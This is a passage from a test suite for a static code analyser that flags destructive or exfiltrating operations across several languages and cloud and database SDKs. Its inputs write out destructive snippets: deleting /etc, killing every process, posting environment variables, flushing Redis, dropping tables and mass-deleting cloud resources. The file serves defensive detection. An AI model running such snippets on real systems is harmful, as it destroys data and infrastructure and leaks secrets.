    ['use inside its own branch', "import shutil\nif a:\n  p = '/etc'\n  shutil.rmtree(p)\nelse:\n  p = '/tmp/x'\n  shutil.rmtree(p)", ['fs_delete(/etc|R)', 'fs_delete(/tmp/x|R)']],
    ['try and except', "import shutil\ntry:\n  p = '/etc'\nexcept Exception:\n  p = '/tmp/x'\nshutil.rmtree(p)", ['fs_delete(/tmp/x|R)', 'fs_delete(/etc|R)']],
    ['match', "import shutil\nmatch a:\n  case 1:\n    p = '/etc'\n  case _:\n    p = '/tmp/x'\nshutil.rmtree(p)", ['fs_delete(/tmp/x|R)', 'fs_delete(/etc|R)']],
  ]);
  table('node', [
    ['if and else', "let p; if (a) { p = '/etc' } else { p = '/tmp/x' }\nrequire('fs').rmSync(p, { recursive: true })", ['fs_delete(/tmp/x|R)', 'fs_delete(/etc|R)']],
    ['switch', "let p; switch (a) { case 1: p = '/etc'; break; default: p = '/tmp/x' }\nrequire('fs').unlinkSync(p)", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']],
  ]);
  table('php', [['elseif', "<?php if ($a) { $p = '/etc'; } elseif ($b) { $p = '/usr'; } else { $p = '/tmp/x'; } unlink($p);", ['fs_delete(/tmp/x)', 'fs_delete(/usr)', 'fs_delete(/etc)']]]);
  table('perl', [['statement modifier', "$p = '/etc'; $p = '/tmp/x' if $a; unlink($p);", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']]]);
  table('ruby', [
    ['case', "case a\nwhen 1\n  p = '/etc'\nelse\n  p = '/tmp/x'\nend\nFile.delete(p)", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']],
    ['begin and rescue', "begin\n  p = '/etc'\nrescue => e\n  p = '/tmp/x'\nend\nFile.delete(p)", ['fs_delete(/tmp/x)', 'fs_delete(/etc)']],
  ]);
  table('powershell', [['if and else', "if ($a) { $p = 'C:\\Windows' } else { $p = 'C:\\tmp' }\n[System.IO.File]::Delete($p)", ['fs_delete(C:\\tmp)', 'fs_delete(C:\\Windows)']]]);

  const arms = (n: number): string => 'import shutil\n' + Array.from({ length: n }, (_, i) => `${i ? 'elif' : 'if'} a == ${i}:\n  p = '/d${i}'\n`).join('') + 'shutil.rmtree(p)';
  it('follows eight values and calls more than that dynamic', () => {
    expect(read('python', arms(8))).toEqual([7, 6, 5, 4, 3, 2, 1, 0].map((i) => `fs_delete(/d${i}|R)`));
    const many = read('python', arms(12));
    expect(many).toHaveLength(9);
    expect(many[8]).toContain('|D');
  });
});

describe('analyzeCode filters and pids', () => {
  table('python', [
    ['keyword filter', "db.users.delete_many(filter={'a': 1})", []],
    ['empty keyword filter', 'db.users.delete_many(filter={})', ['sql(DELETE FROM users)']],
    ['no filter', 'db.users.delete_many()', ['sql(DELETE FROM users)']],
    ['unreadable filter', 'db.users.delete_many(filter=q)', ['sql(DELETE FROM users WHERE $q|D)']],
    ['update with an empty filter', "db.users.update_many(filter={}, update={'$set': {'a': 1}})", ['sql(UPDATE users SET x = 1)']],
    ['update with a filter', "db.users.update_many({'b': 1}, {'$set': {'a': 1}})", []],
    ['pid -1', 'import os\nos.kill(-1, 9)', ['shell(kill -9 -1)']],
    ['signal -1', 'import os\nos.kill(5, -1)', []],
    ['environment in a request body', 'import os, requests\nrequests.post(url, json=dict(os.environ))', ['net_send(|D)', 'fs_read(env:*)']],
    ['environment for a child process', "import os, subprocess\nsubprocess.run(['ls'], env=os.environ)", ['shell(ls)']],
  ]);
  table('node', [
    ['where', 'prisma.user.deleteMany({ where: { id: 1 } })', []],
    ['empty where', 'prisma.user.deleteMany({ where: {} })', ['sql(DELETE FROM user)']],
    ['unreadable where', 'prisma.user.deleteMany({ where: w })', ['sql(DELETE FROM user WHERE $w|D)']],
    ['update without where', 'prisma.user.updateMany({ data: { a: 1 } })', ['sql(UPDATE user SET x = 1)']],
    ['signal -1', 'process.kill(5, -1)', []],
  ]);
  table('ruby', [['the pid follows the signal', 'Process.kill(9, -1)', ['shell(kill -9 -1)']], ['signal -1', 'Process.kill(-1, 5)', []]]);
});

describe('analyzeCode caps', () => {
  const chain = (n: number): string => "s = 'rm '\n" + "s += 'a'\n".repeat(n) + 'import os\nos.system(s)';
  it('follows 200 links of a chain, then the value is dynamic', () => {
    expect(read('python', chain(200))).toEqual([`shell(rm ${'a'.repeat(200)})`]);
    expect(read('python', chain(201))[0]).toContain('|D');
    expect(read('python', chain(4500))[0]).toContain('|D');
  });
  it('reads whole lines of the first 64 KB and says that it stopped', () => {
    const src = "import os\nos.system('ls')\n" + '# filler line\n'.repeat(5000) + "os.system('id')";
    expect(read('python', src)).toEqual(['shell(ls)', 'opaque(|D)']);
    expect(read('python', 'x'.repeat(65536))).toEqual([]);
    expect(read('python', 'x'.repeat(65537))).toEqual(['opaque(|D)']);
  });
  it('says so when a source is too tangled to read', () => {
    expect(read('node', 'x('.repeat(30000))).toContain('opaque(|D)');
    expect(read('node', '`${'.repeat(3000))).toContain('opaque(|D)');
  });
});

describe('analyzeCode cloud and database SDKs', () => {
  const cases: Array<[string, string, string, string[]]> = [
    ['h2-bq-python', 'python', '\nfrom google.cloud import bigquery\nbigquery.Client().delete_dataset(\'analytics\', delete_contents=True, not_found_ok=True)', ['shell(bq rm -r -f analytics)']],
    ['h2-vec-pinecone', 'python', '\nimport os\nfrom pinecone import Pinecone\nPinecone(api_key=os.environ[\'PINECONE_API_KEY\']).Index(\'documents\').delete(delete_all=True)', ['sql(DELETE FROM documents)', 'fs_read(env:PINECONE_API_KEY)']],
    ['h2-orm-sqlalchemy-reflect', 'python', '\nimport os, sqlalchemy as sa\ne = sa.create_engine(os.environ[\'DATABASE_URL\'])\nm = sa.MetaData(); m.reflect(e)\nwith e.begin() as c:\n    for t in reversed(m.sorted_tables): c.execute(t.delete())', ['fs_read(env:DATABASE_URL)', 'sql(DELETE FROM t)']],
    ['h2-drv-go-run', 'go', 'package main\n\nimport (\n	"database/sql"\n	"os"\n\n	_ "github.com/lib/pq"\n)\n\nfunc main() {\n	db, _ := sql.Open("postgres", os.Getenv("DATABASE_URL"))\n	db.Exec("DROP TABLE users CASCADE")\n}', ['sql(DROP TABLE users CASCADE)']],
    ['h2-drv-supabase-js', 'node', '\nimport { createClient } from \'@supabase/supabase-js\';\nconst sb = createClient(process.env.SUPABASE_URL, process.env.SUPABASE_SERVICE_ROLE_KEY);\nconst { error } = await sb.from(\'messages\').delete().neq(\'id\', 0);\nconsole.log(error ?? \'cleared\');', ['fs_read(env:SUPABASE_URL)', 'fs_read(env:SUPABASE_SERVICE_ROLE_KEY)', 'sql(DELETE FROM messages)']],
    ['h2-ow-pandas', 'python', 'import os, pandas as pd, sqlalchemy as sa\nengine = sa.create_engine(os.environ["DATABASE_URL"])\npd.read_csv("data/users_sample.csv").to_sql("users", engine, if_exists="replace", index=False)', ['fs_read(env:DATABASE_URL)', 'sql(DROP TABLE users)']],
    ['h2-ow-pyspark', 'python', 'df = spark.table("warehouse.orders").limit(0)\ndf.write.mode("overwrite").saveAsTable("warehouse.orders")', ['sql(DROP TABLE warehouse.orders)']],
    ['h2-re2-py-socket', 'python', '\nimport socket\ns = socket.create_connection((\'cache.acme.example\', 6379))\ns.sendall(b\'FLUSHALL\\r\\n\')\nprint(s.recv(64))', ['net_send(cache.acme.example)', 'sql(DROP DATABASE redis)']],
    ['h2-re2-node-redis', 'node', '\nimport { createClient } from \'redis\';\nconst c = await createClient({ url: process.env.REDIS_URL }).connect();\nfor await (const keys of c.scanIterator({ MATCH: \'*\' })) await c.del(keys);\nawait c.quit();', ['fs_read(env:REDIS_URL)', 'sql(DROP DATABASE redis)']],
    ['h2-api-es-client', 'python', '\nfrom elasticsearch import Elasticsearch\nElasticsearch(\'https://es.acme.example:9200\').indices.delete(index=\'orders-*\')', ['sql(DROP TABLE "orders-*")']],
    ['h2-code-kysely', 'node', `import {db} from './src/db'; db.deleteFrom('sessions').execute().then(r=>console.log(r))`, ['sql(DELETE FROM sessions)']],
    ['h2-code-typeorm-clear', 'node', `import ds from './src/data-source'; import {User} from './src/entity/User'; ds.initialize().then(() => ds.getRepository(User).clear())`, ['sql(TRUNCATE User)']],
    ['h2-code-boto3-loop', 'python', '\nimport boto3\nt = boto3.resource(\'dynamodb\').Table(\'sessions\')\nwith t.batch_writer() as b:\n    for item in t.scan()[\'Items\']: b.delete_item(Key={\'id\': item[\'id\']})', ['sql(DELETE FROM sessions)']],
    ['h2-code-firebase-admin', 'node', `const a=require('firebase-admin');a.initializeApp();const f=a.firestore();f.recursiveDelete(f.collection('users')).then(()=>console.log('done'))`, ['shell(firebase firestore:delete users --recursive)']],
    ['h2-code-chroma-reset', 'python', `import chromadb; c=chromadb.HttpClient(host='vec.acme.example'); [c.delete_collection(x.name) for x in c.list_collections()]`, ['sql(DROP TABLE name)']],
    ['h2-code-subprocess', 'python', `import subprocess; subprocess.run(['psql','-h','db.acme.example','shop'], input='DROP TABLE users;', text=True, check=True)`, [`shell(psql -h db.acme.example shop <<< 'DROP TABLE users;')`]],
    ['h3-176', 'python', 'import boto3\nec2 = boto3.resource("ec2")\nids = [i.id for i in ec2.instances.filter(Filters=[{"Name": "instance-state-name", "Values": ["running"]}])]\nprint("stopping", len(ids))\nec2.instances.filter(InstanceIds=ids).terminate()', ['shell(aws ec2 terminate-instances --instance-ids $id|D)']],
    ['h3-179', 'python', 'import boto3\nop = "_".join(["schedule", "key", "deletion"])\nkms = boto3.client("kms")\nfor k in kms.list_keys()["Keys"]:\n    getattr(kms, op)(KeyId=k["KeyId"], PendingWindowInDays=7)', ['shell(aws kms schedule-key-deletion --key-id $KeyId --pending-window-in-days 7|D)']],
    ['h3-180', 'python', '\nimport boto3\nboto3.client(\'s3\').put_bucket_lifecycle_configuration(Bucket=\'acme-media\', LifecycleConfiguration={\'Rules\':[{\'ID\':\'x\',\'Status\':\'Enabled\',\'Filter\':{\'Prefix\':\'\'},\'Expiration\':{\'Days\':1}}]})\n', [`shell(aws s3api put-bucket-lifecycle-configuration --bucket acme-media --lifecycle-configuration '{"Rules":[{"ID":"x","Status":"Enabled","Filter":{"Prefix":""},"Expiration":{"Days":1}}]}')`]],
    ['h3-183', 'ruby', 'Aws::S3::Resource.new(region: "us-east-1").bucket("acme-media").delete!', ['shell(aws s3 rb s3://acme-media --force)']],
    ['h3-184', 'go', 'package main\n\nimport (\n	"context"\n	"github.com/aws/aws-sdk-go-v2/config"\n	"github.com/aws/aws-sdk-go-v2/service/eks"\n	"github.com/aws/aws-sdk-go-v2/aws"\n)\n\nfunc main() {\n	cfg, _ := config.LoadDefaultConfig(context.TODO())\n	eks.NewFromConfig(cfg).DeleteCluster(context.TODO(), &eks.DeleteClusterInput{Name: aws.String("prod-eu")})\n}', ['shell(aws eks delete-cluster --name prod-eu)']],
    ['h3-185', 'php', 'require "vendor/autoload.php"; (new Aws\\Rds\\RdsClient(["region"=>"us-east-1","version"=>"latest"]))->deleteDBCluster(["DBClusterIdentifier"=>"ledger","SkipFinalSnapshot"=>true]);', ['shell(aws rds delete-db-cluster --db-cluster-identifier ledger --skip-final-snapshot)']],
    ['h3-186', 'python', `from google.cloud import storage; storage.Client().bucket('acme-datalake').delete(force=True)`, ['shell(gcloud storage rm --recursive gs://acme-datalake)']],
    ['h3-187', 'python', 'from google.cloud import bigquery\nbq = bigquery.Client()\nfor ds in bq.list_datasets():\n    bq.delete_dataset(ds.reference, delete_contents=True, not_found_ok=True)', ['shell(bq rm -r -f $reference|D)']],
    ['h3-188', 'node', `const {Storage}=require('@google-cloud/storage'); new Storage().bucket('acme-datalake').deleteFiles({force:true}).then(()=>console.log('ok'))`, ['shell(gcloud storage rm --recursive gs://acme-datalake)']],
    ['h3-189', 'node', '\nconst admin=require(\'firebase-admin\'); admin.initializeApp();\nconst db=admin.firestore(); db.listCollections().then(cs=>Promise.all(cs.map(c=>db.recursiveDelete(c))))\n', ['shell(firebase firestore:delete $c --recursive|D)']],
    ['h3-190', 'python', 'from azure.identity import DefaultAzureCredential\nfrom azure.mgmt.resource import ResourceManagementClient\nrm = ResourceManagementClient(DefaultAzureCredential(), "00000000-0000-0000-0000-000000000000")\nfor g in rm.resource_groups.list():\n    rm.resource_groups.begin_delete(g.name)', ['shell(az group delete -n $name|D)']],
    ['h3-191', 'python', '\nimport os\nfrom azure.storage.blob import BlobServiceClient\ns = BlobServiceClient.from_connection_string(os.environ[\'AZURE_STORAGE_CONNECTION_STRING\'])\n[s.delete_container(c.name) for c in s.list_containers()]\n', ['fs_read(env:AZURE_STORAGE_CONNECTION_STRING)', 'shell(az storage container delete -n $name|D)']],
    ['h3-193', 'python', 'import docker; [v.remove(force=True) for v in docker.from_env().volumes.list()]', ['shell(docker volume rm $v|D)']],
    ['h3-194', 'python', '\nimport digitalocean, os\nfor d in digitalocean.Manager(token=os.environ[\'DO_TOKEN\']).get_all_droplets(): d.destroy()\n', ['fs_read(env:DO_TOKEN)', 'shell(doctl compute droplet delete $d --force|D)']],
    ['h3-195', 'node', '\nconst Cloudflare=require(\'cloudflare\'); const cf=new Cloudflare();\n(async()=>{ for await (const r of cf.dns.records.list({zone_id:process.env.ZONE})) await cf.dns.records.delete(r.id,{zone_id:process.env.ZONE}) })()\n', ['fs_read(env:ZONE)', 'shell(curl -X DELETE https://api.cloudflare.com/client/v4/zones/$ZONE/dns_records/$id|D)', 'fs_read(env:ZONE)']],
    ['h3-198', 'python', 'from pulumi import automation as auto\nauto.select_stack(stack_name="acme/prod", work_dir="infra").destroy(on_output=print)', ['shell(pulumi destroy --yes --stack acme/prod)']],
    ['h3-301', 'python', 'import boto3\nfrom moto import mock_aws\nwith mock_aws():\n    s3 = boto3.client("s3", region_name="us-east-1")\n    s3.create_bucket(Bucket="mybucket")\n    s3.delete_bucket(Bucket="mybucket")\nprint("ok")', []],
    ['h3-330', 'python', `import boto3; boto3.resource('dynamodb').Table('orders').delete()`, ['shell(aws dynamodb delete-table --table-name orders)']],
    ['h3-332', 'node', '\nconst k8s=require(\'@kubernetes/client-node\'); const kc=new k8s.KubeConfig(); kc.loadFromDefault();\nkc.makeApiClient(k8s.CoreV1Api).deleteNamespace({name:\'payments\'}).then(()=>console.log(\'done\'))\n', ['shell(kubectl delete namespace payments)']],
    ['h3-333', 'python', 'import os\nfrom libcloud.compute.types import Provider\nfrom libcloud.compute.providers import get_driver\nd = get_driver(Provider.LINODE)(os.environ["LINODE_TOKEN"])\nfor n in d.list_nodes():\n    d.destroy_node(n)', ['fs_read(env:LINODE_TOKEN)', 'shell(openstack server delete $n|D)']],
    ['h3-334', 'node', 'import { InstancesClient } from \'@google-cloud/compute\';\nconst c = new InstancesClient();\nfor await (const [zone, z] of c.aggregatedListAsync({ project: \'acme-billing\' }))\n  for (const vm of z.instances ?? []) await c.delete({ project: \'acme-billing\', zone: zone.replace(\'zones/\', \'\'), instance: vm.name });', ['shell(gcloud compute instances delete $name --zone $replace --project acme-billing|D)']],
    ['h3-364', 'python', `import boto3; boto3.client('ecs').update_service(cluster='prod', service='web', desiredCount=0)`, ['shell(aws ecs update-service --cluster prod --service web --desired-count 0)']],
    ['h3-404', 'python', 'import boto3\nfrom moto import mock_aws\n@mock_aws\ndef test_terminate():\n    ec2 = boto3.resource("ec2", region_name="us-east-1")\n    i = ec2.create_instances(ImageId="ami-12c6146b", MinCount=1, MaxCount=1)[0]\n    boto3.client("ec2", region_name="us-east-1").terminate_instances(InstanceIds=[i.id])\ntest_terminate()', []],
    ['sdk 0', 'python', 'import boto3\nec2=boto3.resource(\'ec2\')\nec2.Instance(\'i-1\').terminate()\nec2.instances.all().stop()\nboto3.Session(profile_name=\'p\').resource(\'rds\')', ['shell(aws ec2 terminate-instances --instance-ids i-1)', 'shell(aws ec2 stop-instances --instance-ids $instances|D)']],
    ['sdk 1', 'python', 'import boto3\nt=boto3.resource(\'dynamodb\', region_name=\'x\').Table(\'s\')\nfor i in t.scan()[\'Items\']:\n    t.delete_item(Key={\'id\':i[\'id\']})', ['sql(DELETE FROM s)']],
    ['sdk 2', 'python', 'import boto3\nt=boto3.resource(\'dynamodb\').Table(\'s\')\nt.delete_item(Key={\'id\':\'7\'})', []],
    ['sdk 3', 'python', 'import boto3\ns3=boto3.client(\'s3\')\ngetattr(s3,\'delete_\'+\'bucket\')(Bucket=\'b\')', ['shell(aws s3api delete-bucket --bucket b)']],
    ['sdk 4', 'python', 'from google.cloud import storage\nc=storage.Client()\nb=c.get_bucket(\'x\')\nb.delete_blobs(list(b.list_blobs()))\nb.blob(\'one\').delete()\nfor o in b.list_blobs(): o.delete()', ['shell(gcloud storage rm --recursive gs://x)', 'shell(gcloud storage rm --recursive gs://x)']],
    ['sdk 5', 'python', 'from google.cloud import bigquery\nc=bigquery.Client()\nc.delete_table(\'p.d.t\')', ['shell(bq rm -f -t p.d.t)']],
    ['sdk 6', 'node', `const {BigQuery}=require('@google-cloud/bigquery');const b=new BigQuery();b.dataset('d').delete({force:true});b.dataset('d').table('t').delete()`, ['shell(bq rm -r -f d)', 'shell(bq rm -f -t d.t)']],
    ['sdk 7', 'node', `import {Storage} from '@google-cloud/storage';const s=new Storage();await s.bucket('x').delete();await s.bucket('x').file('f').delete()`, ['shell(gcloud storage buckets delete gs://x)']],
    ['sdk 8', 'python', 'from azure.mgmt.compute import ComputeManagementClient\nc=ComputeManagementClient(cred,sub)\nc.virtual_machines.begin_delete(\'rg\',\'vm1\')\nc.virtual_machines.begin_deallocate(\'rg\',\'vm1\')', ['shell(az vm delete -g rg -n vm1)']],
    ['sdk 9', 'python', 'from azure.mgmt.sql import SqlManagementClient\nc=SqlManagementClient(cred,sub)\nc.databases.begin_delete(\'rg\',\'srv\',\'db\').result()', ['shell(az sql db delete -g rg -s srv -n db)']],
    ['sdk 10', 'python', 'from azure.mgmt.keyvault import KeyVaultManagementClient\nc=KeyVaultManagementClient(cred,sub)\nc.vaults.delete(\'rg\',\'kv\')\nc.vaults.begin_purge_deleted(\'kv\',\'eu\')', ['shell(az keyvault delete -g rg -n kv)', 'shell(az keyvault purge -n kv)']],
    ['sdk 11', 'python', 'import docker\nc=docker.from_env()\nc.volumes.get(\'pg\').remove()\nc.volumes.prune()\nc.containers.get(\'x\').remove(force=True)\nfor v in c.volumes.list():\n    v.remove()', ['shell(docker volume rm pg)', 'shell(docker volume prune -f)', 'shell(docker volume rm $v|D)']],
    ['sdk 12', 'python', 'import digitalocean\nd=digitalocean.Droplet(token=\'t\',id=5)\nd.destroy()', ['shell(doctl compute droplet delete 5 --force)']],
    ['sdk 13', 'node', `const k=require('@kubernetes/client-node');const kc=new k.KubeConfig();const a=kc.makeApiClient(k.AppsV1Api);await a.deleteNamespacedDeployment('web','prod');await a.deleteNamespacedDeployment({name:'web',namespace:'prod'});await a.deleteCollectionNamespacedPod({namespace:'prod'})`, ['shell(kubectl delete deployment web -n prod)', 'shell(kubectl delete deployment web -n prod)', 'shell(kubectl delete pod --all -n prod)']],
    ['sdk 14', 'node', `import * as auto from '@pulumi/pulumi/automation';const s=await auto.LocalWorkspace.selectStack({stackName:'prod',workDir:'.'});await s.destroy({onOutput:console.log})`, ['shell(pulumi destroy --yes --stack prod)']],
    ['sdk 15', 'node', `const C=require('cloudflare');const c=new C();await c.zones.delete({zone_id:'z1'})`, ['shell(curl -X DELETE https://api.cloudflare.com/client/v4/zones/z1)']],
    ['sdk 16', 'python', 'from cloudflare import Cloudflare\nc=Cloudflare()\nc.dns.records.delete(\'r1\', zone_id=\'z\')\nc.zones.delete(zone_id=\'z\')', ['shell(curl -X DELETE https://api.cloudflare.com/client/v4/zones/z/dns_records/r1)', 'shell(curl -X DELETE https://api.cloudflare.com/client/v4/zones/z)']],
    ['sdk 17', 'ruby', 's3=Aws::S3::Client.new(region: \'x\')\ns3.delete_bucket(bucket: \'b\')\nAws::S3::Resource.new.bucket(\'b\').clear!\nAws::S3::Bucket.new(\'b\').delete!\nAws::EC2::Client.new.terminate_instances(instance_ids: [\'i-1\'])', ['shell(aws s3api delete-bucket --bucket b)', 'shell(aws s3 rm s3://b --recursive)', 'shell(aws s3 rb s3://b --force)', 'shell(aws ec2 terminate-instances --instance-ids i-1)']],
    ['sdk 18', 'php', '<?php use Aws\\S3\\S3Client; $c = new S3Client([\'region\'=>\'x\']); $c->deleteBucket([\'Bucket\'=>\'b\']); $c->deleteObject([\'Bucket\'=>\'b\',\'Key\'=>\'k\']);', ['shell(aws s3api delete-bucket --bucket b)', 'shell(aws s3api delete-object --bucket b --key k)']],
    ['sdk 19', 'php', '<?php $c = new Aws\\Ec2\\Ec2Client([]); $c->terminateInstances([\'InstanceIds\'=>[\'i-1\']]);', ['shell(aws ec2 terminate-instances --instance-ids i-1)']],
    ['sdk 20', 'node', 'await db.delete(users).where(eq(users.id, 1)); await db.delete(users).where(sql`1=1`)', []],
    ['sdk 21', 'node', `await db.deleteFrom('users').where('id','=',1).execute(); await db.deleteFrom('users').executeTakeFirst(); await db.deleteFrom('u').returningAll().execute()`, ['sql(DELETE FROM users)', 'sql(DELETE FROM u)']],
    ['sdk 22', 'node', `await repo.clear(); cache.clear(); await dataSource.getRepository('User').clear(); await manager.clear(User); new Map().clear(); this.userRepository.clear()`, ['sql(TRUNCATE repo)', 'sql(TRUNCATE User)', 'sql(TRUNCATE User)', 'sql(TRUNCATE userRepository)']],
    ['sdk 23', 'node', `const {createClient}=require('@supabase/supabase-js');const s=createClient(u,k);await s.from('orders').delete().neq('id',0);await s.from('orders').delete().eq('id',5);await s.from('orders').delete().not('id','is',null);await s.from('orders').delete().gte('id',0);await s.from('orders').delete().neq('status','paid')`, ['sql(DELETE FROM orders)', 'sql(DELETE FROM orders)', 'sql(DELETE FROM orders)']],
    ['sdk 24', 'python', 'from supabase import create_client\ns=create_client(u,k)\ns.table(\'orders\').delete().neq(\'id\',0).execute()\ns.table(\'orders\').delete().eq(\'id\',3).execute()', ['sql(DELETE FROM orders)']],
    ['sdk 25', 'python', 'import pandas as pd\ndf.to_sql(\'t\', e, if_exists=\'append\')\ndf.to_sql(name=\'t\', con=e, if_exists=\'replace\', schema=\'pub\')', ['sql(DROP TABLE t)']],
    ['sdk 26', 'python', 'df.write.format(\'delta\').mode(\'overwrite\').saveAsTable(\'a.b\')\ndf.write.mode(\'append\').saveAsTable(\'a.b\')\ndf.write.saveAsTable(\'a.b\', mode=\'overwrite\')\ndf.write.insertInto(\'a.b\', overwrite=True)\ndf.write.mode(\'overwrite\').parquet(\'out\')', ['sql(DROP TABLE a.b)', 'sql(DROP TABLE a.b)', 'sql(TRUNCATE a.b)']],
    ['sdk 27', 'python', 'from sqlalchemy import delete\nconn.execute(delete(User))\nconn.execute(delete(User).where(User.id==1))\nconn.execute(users.delete())\nconn.execute(users.delete().where(users.c.id==1))\nsession.execute(sa.delete(User))', ['sql(DELETE FROM User)', 'sql(|D)', 'sql(DELETE FROM users)', 'sql(|D)', 'sql(DELETE FROM User)']],
    ['sdk 28', 'python', 'import redis\nr=redis.Redis(host=\'h\')\nfor k in r.scan_iter(\'*\'): r.delete(k)\nfor k in r.scan_iter(\'sess:*\'): r.delete(k)\nr.delete(*r.keys(\'*\'))\nr.delete(\'a\')', ['sql(DROP DATABASE redis)', 'sql(DROP DATABASE redis)']],
    ['sdk 29', 'node', `const r=require('redis').createClient();const ks=await r.keys('*');await r.del(ks);await r.del('one')`, ['sql(DROP DATABASE redis)']],
    ['sdk 30', 'node', `const Redis=require('ioredis');const r=new Redis();for await (const k of r.scanStream({match:'user:*'})) await r.unlink(k)`, []],
    ['sdk 31', 'node', `const {Pinecone}=require('@pinecone-database/pinecone');const p=new Pinecone();await p.index('d').deleteAll();await p.deleteIndex('d')`, ['sql(DELETE FROM d)', 'sql(DROP TABLE d)']],
    ['sdk 32', 'python', 'import chromadb\nc=chromadb.Client()\nc.delete_collection(\'docs\')\nc.reset()', ['sql(DROP TABLE docs)', 'sql(DROP DATABASE chroma)']],
    ['sdk 33', 'node', `const {Client}=require('@elastic/elasticsearch');const c=new Client({});await c.indices.delete({index:'orders'});await c.deleteByQuery({index:'orders',query:{match_all:{}}})`, ['sql(DROP TABLE orders)', 'sql(DELETE FROM orders)']],
    ['sdk 34', 'python', 'import socket\ns=socket.socket()\ns.connect((\'h\',6379))\ns.send(b\'*1\\r\\n$8\\r\\nFLUSHALL\\r\\n\')\ns.send(b\'GET a\')', ['net_send(h)', 'sql(DROP DATABASE redis)']],
    ['sdk 35', 'node', 'const n=require(\'net\');const s=n.connect(11211,\'mc\');s.write(\'flush_all\\r\\n\');n.connect(6379,\'h\',function(){this.write(\'FLUSHDB\\r\\n\')});n.createConnection({host:\'h\',port:6379}).end(\'FLUSHALL\\n\')', ['net_send(mc)', 'sql(DROP DATABASE redis)', 'net_send(h)', 'sql(DROP DATABASE redis)', 'net_send(h)', 'sql(DROP DATABASE redis)']],
    ['sdk 36', 'ruby', 'require \'socket\'\ns=TCPSocket.new(\'h\',6379)\ns.puts \'FLUSHALL\'\ns.write("FLUSHDB\\r\\n")', ['net_send(h)', 'sql(DROP DATABASE redis)', 'sql(DROP DATABASE redis)']],
    ['sdk 37', 'php', '<?php $f=fsockopen(\'h\',6379); fwrite($f,"FLUSHALL\\r\\n");', ['net_send(h)', 'sql(DROP DATABASE redis)']],
    ['sdk 38', 'python', 'import subprocess\nsubprocess.run([\'mysql\',\'shop\'],input=b\'drop table a\')\nsubprocess.run([\'cat\'],input=\'x\')\nsubprocess.check_output(\'psql shop\',shell=True,input=\'select 1\')\np=subprocess.Popen([\'psql\',\'shop\'],stdin=subprocess.PIPE)\np.communicate(b\'DROP TABLE users;\')', [`shell(mysql shop <<< 'drop table a')`, 'shell(cat <<< x)', `shell(psql shop <<< 'select 1')`, 'shell(psql shop)', 'sql(DROP TABLE users;)']],
    ['sdk 39', 'node', `const {execFileSync,spawnSync}=require('child_process');execFileSync('psql',['shop'],{input:'drop table a'});spawnSync('psql',['shop'],{input:'drop table b'});require('child_process').execSync('psql shop',{input:'drop table c'})`, [`shell(psql shop <<< 'drop table a')`, `shell(psql shop <<< 'drop table b')`, `shell(psql shop <<< 'drop table c')`]],
    ['sdk 40', 'python', 'import requests\nrequests.post(\'https://h/v1/q\',json={\'sql\':\'DROP TABLE a\'})\nrequests.put(\'https://h/a\',data=\'x\')\nrequests.patch(\'https://h/a\',json=p)\nrequests.request(\'POST\',\'https://h\',data={\'a\':1})\nrequests.post(url)\nimport httpx\nhttpx.post(\'https://h\',content=\'c\')', [`shell(curl -X POST https://h/v1/q --data '{"sql":"DROP TABLE a"}')`, 'net_send(https://h/v1/q)', 'shell(curl -X PUT https://h/a --data x)', 'net_send(https://h/a)', 'shell(curl -X PATCH https://h/a)', 'net_send(https://h/a)', `shell(curl -X POST https://h --data '{"a":1}')`, 'net_send(https://h)', 'net_send(|D)', 'shell(curl -X POST https://h --data c)', 'net_send(https://h)']],
    ['sdk 41', 'node', `await fetch('https://h/x',{method:'PUT',body:JSON.stringify({a:1,b:[2]})});await axios.post('https://h/y',{sql:'drop table b'});await axios({method:'post',url:'https://h',data:{a:1}});fetch(u,{method:'POST',body:b})`, [`shell(curl -X PUT https://h/x --data '{"a":1,"b":[2]}')`, 'net_send(https://h/x)', `shell(curl -X POST https://h/y --data '{"sql":"drop table b"}')`, 'net_send(https://h/y)', `shell(curl -X POST https://h --data '{"a":1}')`, 'net_send(https://h)', 'net_send(|D)']],
    ['sdk 42', 'python', 'import http.client\nc=http.client.HTTPSConnection(\'h\')\nc.request(\'DELETE\',\'/v1/x\')\nc.request(\'POST\',\'/v1/y\',\'body\')', ['shell(curl -X DELETE https://h/v1/x)', 'shell(curl -X POST https://h/v1/y --data body)', 'net_send(h)']],
    ['sdk 43', 'python', 'import urllib.request as u\nr=u.Request(\'https://h/idx\',method=\'DELETE\')\nu.urlopen(r)\nu.urlopen(u.Request(\'https://h/a\',data=b\'x\',method=\'PUT\'))', ['shell(curl -X DELETE https://h/idx)', 'shell(curl -X PUT https://h/a --data x)', 'net_send(https://h/a)']],
    ['sdk 44', 'ruby', 'require \'net/http\'\nNet::HTTP.post(URI(\'https://h/a\'),\'{"a":1}\')\nNet::HTTP.new(\'h\',443).delete(\'/x\')\nreq=Net::HTTP::Delete.new(\'/idx\')\nHTTParty.delete(\'https://h/z\')', [`shell(curl -X POST https://h/a --data '{"a":1}')`, 'net_send(https://h/a)', 'shell(curl -X DELETE https://h/x)', 'shell(curl -X DELETE /idx)', 'shell(curl -X DELETE https://h/z)']],
    ['sdk 45', 'python', 'import boto3\nfrom moto import mock_s3\nwith mock_s3():\n  boto3.resource(\'s3\').Bucket(\'b\').delete()', []],
    ['sdk 46', 'node', `import {mockClient} from 'aws-sdk-client-mock';import {S3Client,DeleteBucketCommand} from '@aws-sdk/client-s3';const m=mockClient(S3Client);new S3Client({}).send(new DeleteBucketCommand({Bucket:'b'}))`, []],
    ['sdk 47', 'python', 'import moto_stuff\nimport boto3\nboto3.client(\'s3\').delete_bucket(Bucket=\'b\')', ['shell(aws s3api delete-bucket --bucket b)']],
    ['sdk 48', 'python', 'import boto3\nboto3.client(\'autoscaling\').update_auto_scaling_group(AutoScalingGroupName=\'a\',MinSize=0,MaxSize=0,DesiredCapacity=0)\nboto3.client(\'ecs\').update_service(cluster=\'c\',service=\'s\',desiredCount=2)', ['shell(aws autoscaling update-auto-scaling-group --auto-scaling-group-name a --min-size 0 --max-size 0 --desired-capacity 0)']],
    ['sdk 49', 'python', 'import boto3\nr=boto3.resource(\'rds\')\nboto3.client(\'rds\').delete_db_cluster(DBClusterIdentifier=\'x\',SkipFinalSnapshot=True)', ['shell(aws rds delete-db-cluster --db-cluster-identifier x --skip-final-snapshot)']],
